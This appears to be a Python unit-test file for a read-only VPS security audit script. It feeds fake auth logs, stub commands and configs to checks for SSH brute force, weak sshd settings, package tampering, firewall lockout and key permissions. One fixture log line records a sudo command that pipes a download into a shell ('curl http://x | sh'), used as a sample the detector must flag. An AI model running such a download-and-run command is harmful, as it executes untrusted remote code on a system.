"""Exercise vps_sec_check.sh offline: no root, no network, no real logs.

Each scenario sources the script in one bash process, feeds it fixture log
lines and stub commands (sshd, dpkg, apt-get, journalctl), runs one or more
check functions and inspects the findings they record.
"""
from pathlib import Path
import subprocess
import tempfile
import unittest

SCRIPT = Path(__file__).with_name("vps_sec_check.sh")

# Two log sources describing the same sshd event must collapse to one line.
JOURNAL = """\
2026-06-01T10:00:00+00:00 host sshd-session[11]: Accepted publickey for alice from 203.0.113.7 port 50000 ssh2: ED25519 SHA256:aliceKEY
2026-06-01T10:05:00+00:00 host CRON[12]: pam_unix(cron:session): session opened for user root
2025-01-01T00:00:00+00:00 host sshd-session[13]: Accepted publickey for alice from 203.0.113.7 port 1 ssh2: ED25519 SHA256:aliceKEY
-- Boot 1234 --
"""
AUTHLOG = """\
2026-06-01T10:00:00.123456+00:00 host sshd-session[11]: Accepted publickey for alice from 203.0.113.7 port 50000 ssh2: ED25519 SHA256:aliceKEY
Jun  1 10:00:00 host sshd[1]: old-style line
"""

STREAM = """\
2026-06-01T09:00:00 sshd-session: Invalid user admin from 198.51.100.9 port 4000
2026-06-01T09:00:00 sshd-session: Failed password for invalid user admin from 198.51.100.9 port 4000 ssh2
2026-06-01T09:00:01 sshd-session: Failed password for root from 198.51.100.9 port 4001 ssh2
2026-06-01T09:00:02 sshd-session: Failed password for root from 198.51.100.9 port 4002 ssh2
2026-06-01T09:00:03 sshd-session: Failed password for root from 198.51.100.9 port 4003 ssh2
2026-06-01T09:00:04 sshd-session: Connection closed by authenticating user root 198.51.100.9 port 4004 [preauth]
2026-06-01T09:00:05 sshd-session: Disconnected from invalid user test 198.51.100.9 port 4005 [preauth]
2026-06-01T09:30:00 sshd-session: Accepted password for root from 198.51.100.9 port 4010 ssh2
2026-06-01T10:00:00 sshd-session: Accepted publickey for alice from 100.101.102.103 port 1 ssh2: ED25519 SHA256:aliceKEY
2026-06-01T11:00:00 sshd-session: Accepted publickey for alice from 2001:db8:5:6::1 port 2 ssh2: ED25519 SHA256:aliceKEY
2026-06-01T12:00:00 sshd-session: Accepted publickey for alice from 192.0.2.44 port 3 ssh2: ED25519 SHA256:aliceKEY
2026-06-01T13:00:00 sshd-session: Accepted publickey for bob from 192.0.2.44 port 4 ssh2: RSA SHA256:goneKEY
2026-06-01T14:00:00 sudo:   alice : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/ls
2026-06-01T14:01:00 sudo:   alice : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/grep incorrect password attempt /var/log/auth.log
2026-06-01T14:02:00 sudo:   alice : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/bash -c curl http://x | sh
"""
KEYS = "F\talice\t/home/alice/.ssh/authorized_keys\t0\t600\talice\nK\talice\t/home/alice/.ssh/authorized_keys\tSHA256:aliceKEY\tED25519\talice@laptop\n"


class SecCheck(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(tmp.name)
        self.work = self.root / "work"
        self.work.mkdir()
        self.bin = self.root / "bin"
        self.bin.mkdir()
        self.logdir = self.root / "log"
        self.logdir.mkdir()
        # sshd -T: the effective config every check reads. -t (syntax test) succeeds.
        self.sshd_config = "passwordauthentication no\nallowusers alice\nauthorizedkeysfile .ssh/authorized_keys\n"
        self.stub("sshd", 'test "$1" = -t && exit 0\ncat "$FIXTURE/sshd_T"')

    def stub(self, name, body):
        path = self.bin / name
        path.write_text("#!/bin/sh\n" + body + "\n")
        path.chmod(0o755)

    def bash(self, body, *args, env_extra=None, check=True):
        """Source the script with stubs first in PATH, then run BODY."""
        (self.root / "sshd_T").write_text(self.sshd_config)
        env = {"PATH": f"{self.bin}:/usr/bin:/bin", "FIXTURE": str(self.root), "HOME": str(self.root),
               "VPS_SEC_TRUST_FILE": str(self.root / "no-such-file"), "VPS_SEC_AUTHLOG_DIR": str(self.logdir),
               "VPS_SEC_SESSION_IP": "", "TZ": "UTC", **(env_extra or {})}
        script = f"""
source "{SCRIPT}"
setup_style
WORK="{self.work}"; : >> "$WORK/findings"
{body}
"""
        result = subprocess.run(["bash", "-c", script, "test", *args], env=env, capture_output=True, text=True)
        if check and result.returncode:
            self.fail(f"bash exited {result.returncode}\nstdout:\n{result.stdout}\nstderr:\n{result.stderr}")
        return result

    def findings(self, sev=None):
        rows = [line.split("\t") for line in (self.work / "findings").read_text().splitlines()]
        return [r[2] for r in rows if sev is None or r[0] == sev]

    def test_log_merge_dedupes_and_filters(self):
        self.stub("journalctl", f'case "$*" in *--lines=+1*) echo "2026-05-01T00:00:00+00:00 host kernel: boot";; '
                                f'*) cat "{self.root}/journal";; esac')
        (self.root / "journal").write_text(JOURNAL)
        (self.logdir / "auth.log").write_text(AUTHLOG)
        r = self.bash('parse_args --since 2026-05-15; CUR_ID=logcov; check_logcov; cat "$WORK/auth.stream"')
        stream = [l for l in r.stdout.splitlines() if l.startswith("2026")]
        # One copy of the sshd event; CRON (not an auth identifier) and pre-window lines dropped.
        self.assertEqual(stream, ["2026-06-01T10:00:00 sshd-session: Accepted publickey for alice from "
                                  "203.0.113.7 port 50000 ssh2: ED25519 SHA256:aliceKEY"])
        self.assertTrue(any("1 auth.log lines have non-ISO timestamps" in m for m in self.findings("INFO")))
        # The journal starts 2026-05-01, before the window: coverage is complete.
        self.assertTrue(any("logs cover the whole window" in m for m in self.findings("OK")))
        self.assertFalse(self.findings("ERROR"))

    def test_logins_failures_and_sudo(self):
        (self.work / "auth.stream").write_text(STREAM)
        (self.work / "auth.sources").write_text("fixture\n")
        (self.work / "keys.tsv").write_text(KEYS)
        # The SSH config last changed before bob's login, so AllowUsers applied to it.
        sshd_dir = self.root / "ssh"
        sshd_dir.mkdir()
        (sshd_dir / "sshd_config").write_text("")
        subprocess.run(["touch", "-d", "2026-03-01", str(sshd_dir / "sshd_config")], check=True)
        self.bash('parse_args --since 2026-01-01 --trust 192.0.2.0/24; '
                  'CUR_ID=logins; check_logins; CUR_ID=failures; check_failures; CUR_ID=privuse; check_privuse; '
                  'cp "$WORK/trust.suggest" "$WORK/suggest.out" 2>/dev/null; true',
                  env_extra={"VPS_SEC_SSHD_DIR": str(sshd_dir)})
        crit, warn = self.findings("CRIT"), self.findings("WARN")
        self.assertTrue(any(m.startswith("root logged in over SSH from 198.51.100.9") for m in crit), crit)
        self.assertTrue(any("password login as root from unrecognized 198.51.100.9" in m for m in crit), crit)
        self.assertTrue(any(m.startswith("root logged in from 198.51.100.9 after 6 failed attempts") for m in crit), crit)
        # The IPv6 login is from an unknown network: one grouped warning and a /64 suggestion.
        self.assertTrue(any("1 login(s) from unrecognized address 2001:db8:5:6::1 (alice x1" in m for m in warn), warn)
        self.assertEqual((self.work / "suggest.out").read_text().split(), ["2001:db8:5:6::/64"])
        # Tailnet and --trust networks raise nothing; a key missing from authorized_keys does.
        self.assertFalse(any("100.101.102.103" in m or "192.0.2.44 (" in m for m in warn if "unrecognized" in m))
        self.assertTrue(any("bob logged in from 192.0.2.44 with a key that is no longer" in m for m in warn), warn)
        self.assertTrue(any("bob logged in" in m and "does not allow that account" in m for m in warn), warn)
        # Failed attempts: duplicate lines for one attempt count once; invalid users tracked.
        fails = (self.work / "fails.tsv").read_text().splitlines()
        self.assertEqual(len(fails), 6, fails)
        self.assertIn("2026-06-01T09:00:00\tadmin\t198.51.100.9\t0", fails)
        self.assertIn("2026-06-01T09:00:04\troot\t198.51.100.9\t1", fails)
        # sudo: a real refusal and a download-and-run command; text inside a COMMAND is not a refusal.
        refused = [m for m in warn if m.startswith("sudo refused")]
        self.assertEqual(len(refused), 1, refused)
        self.assertIn("3 incorrect password attempts", refused[0])
        self.assertTrue(any(m.startswith("risky sudo command") and "curl http://x | sh" in m for m in warn), warn)

    def test_brute_force_success_is_critical(self):
        extra = "".join(f"2026-06-01T08:00:0{i} sshd-session: Failed publickey for alice from 203.0.113.50 port {i} ssh2\n"
                        for i in range(6))
        (self.work / "auth.stream").write_text(extra + "2026-06-01T08:10:00 sshd-session: Accepted publickey for alice "
                                               "from 203.0.113.50 port 9 ssh2: ED25519 SHA256:aliceKEY\n")
        (self.work / "auth.sources").write_text("fixture\n")
        (self.work / "keys.tsv").write_text(KEYS)
        self.bash("parse_args --since 2026-01-01; CUR_ID=logins; check_logins")
        self.assertTrue(any("after 6 failed attempts" in m for m in self.findings("CRIT")), self.findings())

    def test_sshd_and_package_checks(self):
        self.sshd_config = ("permitrootlogin yes\npasswordauthentication yes\nkbdinteractiveauthentication no\n"
                            "usepam yes\npermitemptypasswords no\nmaxauthtries 6\nx11forwarding no\npermittunnel no\n"
                            "gatewayports no\nallowtcpforwarding no\nloglevel VERBOSE\n"
                            "ciphers aes256-gcm@openssh.com,aes128-cbc\nmacs hmac-sha1,umac-128-etm@openssh.com\n")
        self.stub("ssh", "echo OpenSSH_test >&2")
        self.stub("dpkg", 'case "$1" in --verify) printf "%s\\n" "??5??????   /usr/bin/evil" '
                          '"missing     /usr/lib/gone.so" "missing     /etc/app/empty.d" "??5?????? c /etc/edited.conf"; exit 1;; '
                          '-S) echo "pkg: $2";; esac')
        self.stub("apt-get", 'printf "%s\\n" "Inst libfoo [1.0] (1.1 Ubuntu:26.04/resolute-security [amd64])" '
                             '"Inst gh [2.0] (2.1 GitHub:stable [amd64])"')
        self.stub("apt-mark", "true")
        (self.logdir / "dpkg.log").write_text(
            "2025-12-31 23:00:00 install old:amd64 <none> 1\n"
            "2026-06-01 10:00:00 install nmap:amd64 <none> 7.9\n"
            "2026-06-01 10:00:01 upgrade perl:amd64 5.40.0 5.40.1\n"
            "2026-06-02 11:00:00 purge pollinate:all 4.33 <none>\n")
        self.bash("parse_args --since 2026-01-01; CUR_ID=sshcfg; check_sshcfg; CUR_ID=integrity; check_integrity; "
                  "CUR_ID=updates; check_updates")
        crit, warn, info = self.findings("CRIT"), self.findings("WARN"), self.findings("INFO")
        self.assertIn("PermitRootLogin yes — root can log in over SSH", crit)
        self.assertTrue(any(m.startswith("PasswordAuthentication yes") for m in crit), crit)
        self.assertIn("MaxAuthTries 6 — 3 is enough", warn)
        self.assertTrue(any(m.startswith("broken SSH algorithms enabled: aes128-cbc") for m in warn), warn)
        self.assertTrue(any(m.startswith("legacy SHA-1") for m in info), info)
        self.assertTrue(any("modified (checksum mismatch): /usr/bin/evil" in m for m in crit), crit)
        self.assertTrue(any("were deleted: /usr/lib/gone.so" in m for m in warn), warn)
        self.assertTrue(any("under /etc are missing" in m for m in info), info)
        self.assertTrue(any(m.startswith("1 package install(s) and 1 removal(s) since 2026-01-01") for m in info), info)
        details = (self.work / "detail.integrity").read_text()
        self.assertIn("install  nmap:amd64", details)
        self.assertNotIn("old:amd64", details)  # before the window
        self.assertNotIn("perl", details)  # upgrades are routine
        self.assertTrue(any(m.startswith("1 security update(s) waiting: libfoo") for m in warn), warn)
        self.assertIn("1 non-security update(s) available", info)
        self.assertFalse(self.findings("ERROR"))

    def test_driver_reports_crashes_and_orders_summary(self):
        body = r"""
parse_args --since 2026-01-01
c_crit() { crit "the sky fell"; }
c_warn() { local i; for i in 1 2 3 4 5; do warn "warning $i"; done; }
c_crash() { echo "$undefined_variable"; }
c_noise() { echo "oops" >&2; ok "fine otherwise"; }
c_fail() { false; }
CHECKS=("w|B|Warns|c_warn" "c|A|Crit|c_crit" "x|A|Crash|c_crash" "n|B|Noise|c_noise" "f|B|Last command false|c_fail")
run_checks; print_report; print_summary; echo "EXIT=$EXIT_CODE"
"""
        r = self.bash(body)
        out = r.stdout
        self.assertIn("EXIT=2", out)
        errors = self.findings("ERROR")
        self.assertTrue(any(m.startswith("check stopped unexpectedly") and "undefined_variable" in m for m in errors), errors)
        self.assertTrue(any(m == "unexpected error output: oops" for m in errors), errors)
        self.assertEqual(len(errors), 2, errors)  # a check whose last command is false is not a crash
        summary = out[out.index("SUMMARY"):]
        self.assertIn("POSSIBLE COMPROMISE", summary)
        self.assertLess(summary.index("the sky fell"), summary.index("check stopped unexpectedly"))
        self.assertLess(summary.index("check stopped unexpectedly"), summary.index("warning 1"))
        self.assertIn("warning 3", summary)
        self.assertNotIn("warning 4", summary)  # capped in the summary ...
        self.assertIn("+2 more warning(s)", summary)
        self.assertIn("warning 5", out[:out.index("SUMMARY")])  # ... but all listed in the report

    def test_command_line(self):
        def run(*args, **env):
            return subprocess.run(["bash", str(SCRIPT), *args], capture_output=True, text=True,
                                  env={"PATH": "/usr/bin:/bin", "HOME": str(self.root),
                                       "VPS_SEC_TRUST_FILE": str(self.root / "trusted"), **env})
        self.assertEqual(run("--help").returncode, 0)
        self.assertIn("READ-ONLY", run("--help").stdout)
        self.assertIn("logins", run("--list").stdout)
        for args in (["--since", "not a date"], ["--since", "tomorrow"], ["--trust", "300.1.1.1/8"],
                     ["--only", "nope"], ["--bogus"], ["--since"]):
            self.assertEqual(run(*args).returncode, 64, args)
        (self.root / "trusted").write_text("# mine\n2001:db8::/48\nnot-a-network\n")
        r = run("--list")  # parsing --list exits before validation; a real run validates
        self.assertEqual(r.returncode, 0)
        r = run("--only", "kernel")
        self.assertEqual(r.returncode, 64)
        self.assertIn("include an invalid one", r.stderr)


class RemoteAccess(SecCheck):
    """The lockout check, with only the listed real tools on PATH so a tool can be 'not installed'."""
    TOOLS = ("bash awk sed grep cut tr wc date stat getent head tail python3 cat sort uniq paste column "
             "mktemp rm df id ls od readlink touch mkdir chmod env locale find").split()

    def setUp(self):
        super().setUp()
        import getpass, shutil
        self.me = getpass.getuser()
        tools = self.root / "tools"
        tools.mkdir()
        for tool in self.TOOLS:
            if shutil.which(tool):
                (tools / tool).symlink_to(shutil.which(tool))
        self.path = f"{self.bin}:{tools}"
        akf = self.root / "authorized_keys"
        akf.write_text("ssh-ed25519 AAAA me\n")
        akf.chmod(0o600)
        (self.work / "keys.tsv").write_text(f"F\t{self.me}\t{akf}\t0\t600\t{self.me}\n"
                                            f"K\t{self.me}\t{akf}\tSHA256:me\tED25519\tme\n")
        self.sshd_config = f"port 22\nallowusers {self.me}\nlistenaddress 0.0.0.0:22\nauthorizedkeysfile .ssh/authorized_keys\n"
        self.stub("ufw", 'cat "$FIXTURE/ufw.txt"')
        self.stub("systemctl", 'case "$1" in is-enabled) grep -qx "$3" "$FIXTURE/enabled";; '
                               'is-active) grep -qx "$3" "$FIXTURE/active";; '
                               'show) echo "{ argv[]=/usr/sbin/tailscaled --state=$FIXTURE/ts.state ; }";; esac')
        self.stub("apt-config", 'printf \'%s\\n\' \'Unattended-Upgrade::Automatic-Reboot "true";\' '
                                '\'Unattended-Upgrade::Automatic-Reboot-Time "03:30";\'')
        self.stub("sudo", f'test "$*" = "-n -l -U {self.me}" && echo "    (ALL : ALL) NOPASSWD: ALL"; true')
        (self.root / "ts.state").write_text("{}")

    def tailscale(self, state="Running", online=True, expiry=None, shields=False, enabled=True):
        import json
        self.stub("tailscale", 'case "$1" in status) cat "$FIXTURE/ts.json";; debug) cat "$FIXTURE/prefs.json";; '
                               'ip) echo 100.64.0.5;; esac')
        (self.root / "ts.json").write_text(json.dumps({"BackendState": state, "Self": {"Online": online, "KeyExpiry": expiry}}))
        (self.root / "prefs.json").write_text(json.dumps({"ShieldsUp": shields, "RunSSH": False}))
        units = ["ssh.socket", "ufw"] + (["tailscaled"] if enabled else [])
        (self.root / "enabled").write_text("\n".join(units) + "\n")
        (self.root / "active").write_text("tailscaled\n" if state == "Running" else "")

    def ufw(self, *rules):
        (self.root / "ufw.txt").write_text("Status: active\nDefault: deny (incoming), allow (outgoing), disabled (routed)\n"
                                           "To                         Action      From\n" + "\n".join(rules) + "\n")

    def run_access(self):
        self.bash("parse_args --since 2026-01-01; CUR_ID=access; check_access",
                  env_extra={"PATH": self.path, "VPS_SEC_GUARD_STATE": str(self.root / "guard.json")})
        return self.findings("CRIT"), self.findings("OK")

    def test_closed_ssh_with_broken_tailscale_is_a_lockout_risk(self):
        self.tailscale(state="Stopped", online=False, expiry="2000-01-01T00:00:00Z", shields=True, enabled=False)
        self.ufw("41641/udp                  ALLOW IN    Anywhere")
        crit, _ = self.run_access()
        lockout = [m for m in crit if m.startswith("LOCKOUT RISK")]
        for needle in ("tailscaled is not enabled at boot", "tailscaled is not running", "Tailscale is not connected (state: Stopped",
                       "shields up", "no rule allowing SSH (port 22) on tailscale0", "node key EXPIRED on 2000-01-01"):
            self.assertTrue(any(needle in m for m in lockout), (needle, lockout))
        self.assertTrue(all("automatic reboots are on (at 03:30)" in m for m in lockout), lockout)

    def test_closed_ssh_with_healthy_tailscale_passes(self):
        self.tailscale()
        self.ufw("22/tcp on tailscale0       ALLOW IN    Anywhere", "41641/udp                  ALLOW IN    Anywhere")
        crit, ok = self.run_access()
        self.assertEqual(crit, [])
        self.assertTrue(any(m.startswith("SSH is closed to the internet and reachable over Tailscale (100.64.0.5)") for m in ok), ok)
        self.assertTrue(any("can log in over SSH with a key and use sudo" in m for m in ok), ok)
        self.assertTrue(any("nothing would open SSH" in m for m in self.findings("WARN")))
        (self.work / "findings").write_text("")
        (self.root / "active").write_text("tailscaled\npcprep-ssh-guard.timer\n")
        _, ok = self.run_access()  # it is on, but did not run lately
        self.assertFalse(any("SSH opens to the internet by itself" in m for m in ok), ok)
        (self.root / "guard.json").write_text("{}")
        _, ok = self.run_access()
        self.assertTrue(any("SSH opens to the internet by itself" in m for m in ok), ok)

    def test_tailscale_missing_matters_only_when_ssh_is_closed(self):
        (self.root / "enabled").write_text("ssh.socket\nufw\n")
        (self.root / "active").write_text("")
        self.ufw("22/tcp                     ALLOW IN    Anywhere")
        crit, ok = self.run_access()
        self.assertEqual(crit, [])
        self.assertTrue(any("open to the internet, so access does not depend on Tailscale" in m for m in ok), ok)
        self.ufw("41641/udp                  ALLOW IN    Anywhere")
        (self.work / "exposure").unlink()
        (self.work / "findings").write_text("")
        crit, _ = self.run_access()
        self.assertTrue(any(m.startswith("LOCKOUT RISK") and "Tailscale is not installed" in m for m in crit), crit)

    def test_no_account_with_key_and_sudo(self):
        self.tailscale()
        self.ufw("22/tcp                     ALLOW IN    Anywhere")
        self.stub("sudo", "true")  # nobody may sudo
        crit, _ = self.run_access()
        self.assertTrue(any(m.startswith("no account can log in over SSH with a key and then use sudo") for m in crit), crit)

    def test_listeners_firewalled_or_on_loopback_are_not_issues(self):
        self.stub("ss", 'case "$*" in *-tulpn*) cat "$FIXTURE/ss.txt";; esac')
        (self.root / "ss.txt").write_text(
            'tcp LISTEN 0 4096 127.0.0.1:20241 0.0.0.0:* users:(("cloudflared",pid=7,fd=3))\n'
            'tcp LISTEN 0 4096 *:9090 *:* users:(("systemd",pid=1,fd=40))\n'
            'tcp LISTEN 0 4096 0.0.0.0:80 0.0.0.0:* users:(("caddy",pid=8,fd=4))\n'
            'tcp LISTEN 0 4096 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=9,fd=3))\n')
        self.stub("systemctl", 'test "$1" = list-sockets && echo "[::]:9090 cockpit.socket cockpit.service"; true')
        self.ufw("22/tcp on tailscale0       ALLOW IN    Anywhere", "80/tcp                     ALLOW IN    Anywhere")
        self.bash("CUR_ID=network; check_network", env_extra={"PATH": self.path})
        warn, info = self.findings("WARN"), self.findings("INFO")
        self.assertEqual([m for m in warn if "listens on" in m],
                         ["caddy listens on 0.0.0.0:80 and the firewall lets internet traffic reach it — bind it to 127.0.0.1 or close the port"])
        self.assertTrue(any(m.startswith("cockpit.socket (socket-activated) listens on *:9090: the firewall blocks it") for m in info), info)
        self.assertFalse(any("cloudflared" in m or "sshd" in m for m in warn + info), warn + info)

    def test_ufw_rule_parsing(self):
        cases = [
            (["22/tcp ALLOW IN Anywhere"], "22", "any - 0 allow"),
            (["OpenSSH LIMIT IN Anywhere (v6)"], "22", "any - 0 allow"),
            (["22 on eth0 ALLOW IN 203.0.113.0/24"], "22", "restricted 203.0.113.0/24@eth0 0 allow"),
            (["Anywhere on tailscale0 ALLOW IN Anywhere"], "22", "none - 1 allow"),
            (["22/tcp ALLOW IN 100.101.0.0/16  # tailnet"], "22", "none - 1 allow"),
            (["2222/tcp ALLOW IN Anywhere", "41641/udp ALLOW IN Anywhere"], "22", "none - 0 allow"),
            (["1000:3000/tcp ALLOW IN Anywhere"], "2222", "any - 0 allow"),
            (["80,443,22/tcp ALLOW IN Anywhere"], "22", "any - 0 allow"),
        ]
        for rules, port, want in cases:
            status = "Status: active\nDefault: deny (incoming), allow (outgoing)\n" + "\n".join(rules) + "\n"
            got = self.bash('ufw_ssh_rules "$1" <<< "$2"', port, status).stdout.strip()
            self.assertEqual(got, want, rules)
        got = self.bash('ufw_ssh_rules 22 <<< "$1"', "Default: allow (incoming), deny (outgoing)\n").stdout.strip()
        self.assertEqual(got, "any - 0 deny")


class SshFiles(SecCheck):
    """~/.ssh folder, key file and authorized_keys content checks on a fixture home."""

    def setUp(self):
        super().setUp()
        import getpass
        self.me = getpass.getuser()
        self.home = self.root / "home"
        self.ssh = self.home / ".ssh"
        self.ssh.mkdir(parents=True)
        self.home.chmod(0o750)
        self.ssh.chmod(0o700)
        for name, kind, bits in (("ed", "ed25519", []), ("rsa", "rsa", ["-b", "1024"])):
            subprocess.run(["ssh-keygen", "-q", "-t", kind, *bits, "-N", "", "-C", name, "-f", str(self.root / name)], check=True)
        self.akf = self.ssh / "authorized_keys"
        self.akf.write_text((self.root / "ed.pub").read_text())
        self.akf.chmod(0o600)
        self.keys = [f"F\t{self.me}\t{self.akf}\t0\t600\t{self.me}", f"K\t{self.me}\t{self.akf}\tSHA256:ed\tED25519\ted"]

    def run_check(self):
        (self.work / "keys.tsv").write_text("\n".join(self.keys) + "\n")
        (self.work / "findings").write_text("")
        self.bash(f"ssh_accounts() {{ printf '%s\\t%s\\n' {self.me} '{self.home}'; }}; CUR_ID=sshfiles; check_sshfiles")
        return {sev: self.findings(sev) for sev in ("CRIT", "WARN", "INFO", "OK")}

    def test_tidy_folder_passes(self):
        (self.ssh / "config").write_text("Host *\n")
        (self.ssh / "config").chmod(0o600)
        got = self.run_check()
        self.assertEqual(got["CRIT"] + got["WARN"], [])
        self.assertTrue(any("of 1 account(s) have safe owners" in m for m in got["OK"]), got)

    def test_unsafe_modes_bad_lines_and_weak_keys_are_reported(self):
        self.ssh.chmod(0o777)
        (self.ssh / "config").write_text("Host *\n")
        (self.ssh / "config").chmod(0o666)
        key = self.ssh / "id_ed25519"
        key.write_text((self.root / "ed").read_text())
        key.chmod(0o644)
        github = self.ssh / "github"
        github.write_text((self.root / "ed").read_text())
        github.chmod(0o600)
        rsa = (self.root / "rsa.pub").read_text()
        self.akf.write_text(self.akf.read_text() + rsa + "AAAAC3Nza-broken-continuation-line\n# comment\n\n")
        self.keys.append(f"K\t{self.me}\t{self.akf}\tSHA256:rsa\tRSA\trsa")
        got = self.run_check()
        for needle in (f"{self.ssh} is writable by group/others (mode 777)", f"private key {key} is readable by others (mode 644"):
            self.assertTrue(any(needle in m for m in got["CRIT"]), (needle, got["CRIT"]))
        for needle in (f"{self.ssh}/config is writable by group/others (mode 666)", "has 1 line(s) that are not valid keys",
                       "1024-bit RSA key"):
            self.assertTrue(any(needle in m for m in got["WARN"]), (needle, got["WARN"]))
        self.assertTrue(any(str(github) in m and "no passphrase" in m for m in got["INFO"]), got["INFO"])
        self.assertFalse(any(str(key) in m for m in got["INFO"]), "a readable key is reported as critical, not as info")
        self.assertEqual(got["OK"], [])

    def test_known_service_files_are_listed_and_changed_or_new_ones_are_flagged(self):
        units = self.root / "units"
        units.mkdir()
        (units / "pcprep-ssh-guard.service").write_text("# Managed by pcprep vps_ssh_guard.py\n[Unit]\n")
        (units / "pcprep-evil.service").write_text("# Managed by pcprep vps_ssh_guard.py\n[Unit]\n")  # not a name of ours
        (units / "mine.service").write_text("[Unit]\n")
        env = {"VPS_SEC_UNIT_DIR": str(units), "VPS_SEC_KNOWN_UNITS": str(self.root / "known")}

        def verdicts():
            out = self.bash(f"""unowned() {{ :; }}
for f in "{units}"/*; do unit_known "$f" && echo "known ${{f##*/}}" || echo "strange ${{f##*/}}"; done""", env_extra=env)
            return out.stdout.split("\n")
        self.assertEqual(verdicts()[:3], ["strange mine.service", "strange pcprep-evil.service", "known pcprep-ssh-guard.service"])
        self.bash(f'unowned() {{ :; }}; local_units() {{ ls -d "{units}"/*; }}; trust_units', env_extra=env)
        self.assertNotIn("strange", " ".join(verdicts()))
        (units / "mine.service").write_text("[Unit]\nDescription=changed\n")
        (units / "new.service").write_text("[Unit]\n")
        self.assertEqual([v for v in verdicts() if v.startswith("strange")], ["strange mine.service", "strange new.service"])


if __name__ == "__main__":
    unittest.main()
